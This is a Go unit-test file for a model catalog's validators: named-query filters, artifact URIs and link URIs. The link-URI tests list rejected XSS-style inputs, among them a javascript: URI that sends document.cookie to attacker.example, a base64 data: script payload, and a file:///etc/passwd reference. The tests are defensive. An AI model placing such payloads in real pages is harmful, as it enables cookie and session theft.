package basecatalog

import (
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func TestValidateNamedQueries(t *testing.T) {
	tests := []struct {
		name          string
		namedQueries  map[string]NamedQuery
		expectError   bool
		errorContains string
	}{
		{
			name: "valid named queries without assetType (defaults to models)",
			namedQueries: map[string]NamedQuery{
				"test-query": {
					Filters: map[string]FieldFilter{
						"name":     {Operator: "=", Value: "my-server"},
						"provider": {Operator: "=", Value: "Anthropic"},
					},
				},
			},
			expectError: false,
		},
		{
			name: "valid named queries with assetType models",
			namedQueries: map[string]NamedQuery{
				"test-query": {
					AssetType: AssetTypeModels,
					Filters: map[string]FieldFilter{
						"name": {Operator: "=", Value: "my-model"},
					},
				},
			},
			expectError: false,
		},
		{
			name: "valid named queries with assetType mcp_servers",
			namedQueries: map[string]NamedQuery{
				"test-query": {
					AssetType: AssetTypeMCPServers,
					Filters: map[string]FieldFilter{
						"name": {Operator: "=", Value: "my-server"},
					},
				},
			},
			expectError: false,
		},
		{
			name: "invalid assetType",
			namedQueries: map[string]NamedQuery{
				"test-query": {
					AssetType: "invalid_type",
					Filters: map[string]FieldFilter{
						"name": {Operator: "=", Value: "value"},
					},
				},
			},
			expectError:   true,
			errorContains: "invalid assetType 'invalid_type'",
		},
		{
			name: "invalid operator",
			namedQueries: map[string]NamedQuery{
				"test-query": {
					Filters: map[string]FieldFilter{
						"name": {Operator: "INVALID", Value: "value"},
					},
				},
			},
			expectError:   true,
			errorContains: "unsupported operator 'INVALID'",
		},
		{
			name: "empty operator",
			namedQueries: map[string]NamedQuery{
				"test-query": {
					Filters: map[string]FieldFilter{
						"name": {Operator: "", Value: "value"},
					},
				},
			},
			expectError:   true,
			errorContains: "operator cannot be empty",
		},
		{
			name: "nil value",
			namedQueries: map[string]NamedQuery{
				"test-query": {
					Filters: map[string]FieldFilter{
						"name": {Operator: "=", Value: nil},
					},
				},
			},
			expectError:   true,
			errorContains: "value cannot be nil",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := ValidateNamedQueries(tt.namedQueries)
			if tt.expectError {
				assert.Error(t, err)
				assert.Contains(t, err.Error(), tt.errorContains)
			} else {
				assert.NoError(t, err)
			}
		})
	}
}

func TestLoaderValidationIntegration(t *testing.T) {
	// Test that the validation logic works correctly
	// (The loader integration is tested in the main loader tests)

	// Test with a valid config
	validConfig := &SourceConfig{
		Catalogs: []ModelSource{},
		NamedQueries: map[string]NamedQuery{
			"valid-query": {
				Filters: map[string]FieldFilter{
					"name": {Operator: "=", Value: "my-server"},
				},
			},
		},
	}

	// This should succeed (we're testing the validation logic, not the file I/O)
	err := ValidateNamedQueries(validConfig.NamedQueries)
	assert.NoError(t, err)

	// Test with an invalid config
	invalidConfig := &SourceConfig{
		Catalogs: []ModelSource{},
		NamedQueries: map[string]NamedQuery{
			"invalid-query": {
				Filters: map[string]FieldFilter{
					"name": {Operator: "INVALID_OP", Value: "value"},
				},
			},
		},
	}

	// This should fail
	err = ValidateNamedQueries(invalidConfig.NamedQueries)
	assert.Error(t, err)
	assert.Contains(t, err.Error(), "unsupported operator 'INVALID_OP'")
}

func TestValidateArtifactURI(t *testing.T) {
	tests := []struct {
		name        string
		uri         string
		expectError bool
		errContains string
	}{
		// Valid URIs
		{
			name:        "valid oci URI",
			uri:         "oci://registry.example.com/model:v1",
			expectError: false,
		},
		{
			name:        "valid https URI",
			uri:         "https://example.com/models/model.bin",
			expectError: false,
		},
		{
			name:        "valid http URI",
			uri:         "http://localhost:8080/model.bin",
			expectError: false,
		},
		{
			name:        "valid s3 URI",
			uri:         "s3://bucket-name/path/to/model",
			expectError: false,
		},
		{
			name:        "valid gs URI",
			uri:         "gs://bucket-name/path/to/model",
			expectError: false,
		},
		{
			name:        "valid az URI",
			uri:         "az://container/path/to/model",
			expectError: false,
		},
		{
			name:        "valid file URI",
			uri:         "file:///path/to/local/model",
			expectError: false,
		},
		// Invalid URIs
		{
			name:        "empty URI",
			uri:         "",
			expectError: true,
			errContains: "cannot be empty",
		},
		{
			name:        "no scheme",
			uri:         "not-a-valid-uri",
			expectError: true,
			errContains: "must have a scheme",
		},
		{
			name:        "unsupported scheme",
			uri:         "ftp://example.com/model",
			expectError: true,
			errContains: "unsupported scheme",
		},
		{
			name:        "invalid scheme custom",
			uri:         "custom://example.com/model",
			expectError: true,
			errContains: "unsupported scheme",
		},
		{
			name:        "just text no colon",
			uri:         "justastring",
			expectError: true,
			errContains: "must have a scheme",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := ValidateArtifactURI(tt.uri)
			if tt.expectError {
				require.Error(t, err)
				assert.Contains(t, err.Error(), tt.errContains)
			} else {
				require.NoError(t, err)
			}
		})
	}
}

func TestValidateLinkURI(t *testing.T) {
	tests := []struct {
		name        string
		uri         string
		expectError bool
		errContains string
	}{
		{
			name: "valid https URL",
			uri:  "https://www.apache.org/licenses/LICENSE-2.0",
		},
		{
			name: "valid http URL",
			uri:  "http://example.com/LICENSE",
		},
		{
			name:        "javascript scheme",
			uri:         "javascript:fetch('https://attacker.example/'+document.cookie)",
			expectError: true,
			errContains: `unsupported scheme "javascript"`,
		},
		{
			name:        "uppercase javascript scheme",
			uri:         "JaVaScRiPt:alert(1)",
			expectError: true,
			errContains: `unsupported scheme "javascript"`,
		},
		{
			name:        "data scheme",
			uri:         "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
			expectError: true,
			errContains: `unsupported scheme "data"`,
		},
		{
			name:        "scheme with an embedded newline",
			uri:         "java\nscript:alert(1)",
			expectError: true,
			errContains: "invalid link URL",
		},
		{
			name:        "file scheme",
			uri:         "file:///etc/passwd",
			expectError: true,
			errContains: `unsupported scheme "file"`,
		},
		{
			name:        "scheme relative URL",
			uri:         "//attacker.example/LICENSE",
			expectError: true,
			errContains: `unsupported scheme ""`,
		},
		{
			name:        "no scheme",
			uri:         "www.example.com/LICENSE",
			expectError: true,
			errContains: `unsupported scheme ""`,
		},
		{
			name:        "empty URL",
			uri:         "",
			expectError: true,
			errContains: "cannot be empty",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := ValidateLinkURI(tt.uri)
			if tt.expectError {
				require.Error(t, err)
				assert.Contains(t, err.Error(), tt.errContains)
			} else {
				require.NoError(t, err)
			}
		})
	}
}

func TestValidateLinkURIOrReference(t *testing.T) {
	tests := []struct {
		name        string
		uri         string
		expectError bool
		errContains string
	}{
		{
			name: "bare org/repo reference",
			uri:  "google/mcp",
		},
		{
			name: "host-qualified reference",
			uri:  "github.com/google/mcp",
		},
		{
			name: "valid https URL",
			uri:  "https://github.com/google/mcp",
		},
		{
			name: "valid http URL",
			uri:  "http://example.com/src",
		},
		{
			name:        "javascript scheme",
			uri:         "javascript:fetch('https://attacker.example/'+document.cookie)",
			expectError: true,
			errContains: `unsupported scheme "javascript"`,
		},
		{
			name:        "uppercase javascript scheme",
			uri:         "JaVaScRiPt:alert(1)",
			expectError: true,
			errContains: `unsupported scheme "javascript"`,
		},
		{
			name:        "data scheme",
			uri:         "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
			expectError: true,
			errContains: `unsupported scheme "data"`,
		},
		{
			name:        "scheme with an embedded newline",
			uri:         "java\nscript:alert(1)",
			expectError: true,
			errContains: "invalid link URL",
		},
		{
			name:        "file scheme",
			uri:         "file:///etc/passwd",
			expectError: true,
			errContains: `unsupported scheme "file"`,
		},
		{
			name:        "scheme relative URL",
			uri:         "//attacker.example/src",
			expectError: true,
			errContains: "must have an http or https scheme",
		},
		{
			name:        "empty URL",
			uri:         "",
			expectError: true,
			errContains: "cannot be empty",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := ValidateLinkURIOrReference(tt.uri)
			if tt.expectError {
				require.Error(t, err)
				assert.Contains(t, err.Error(), tt.errContains)
			} else {
				require.NoError(t, err)
			}
		})
	}
}
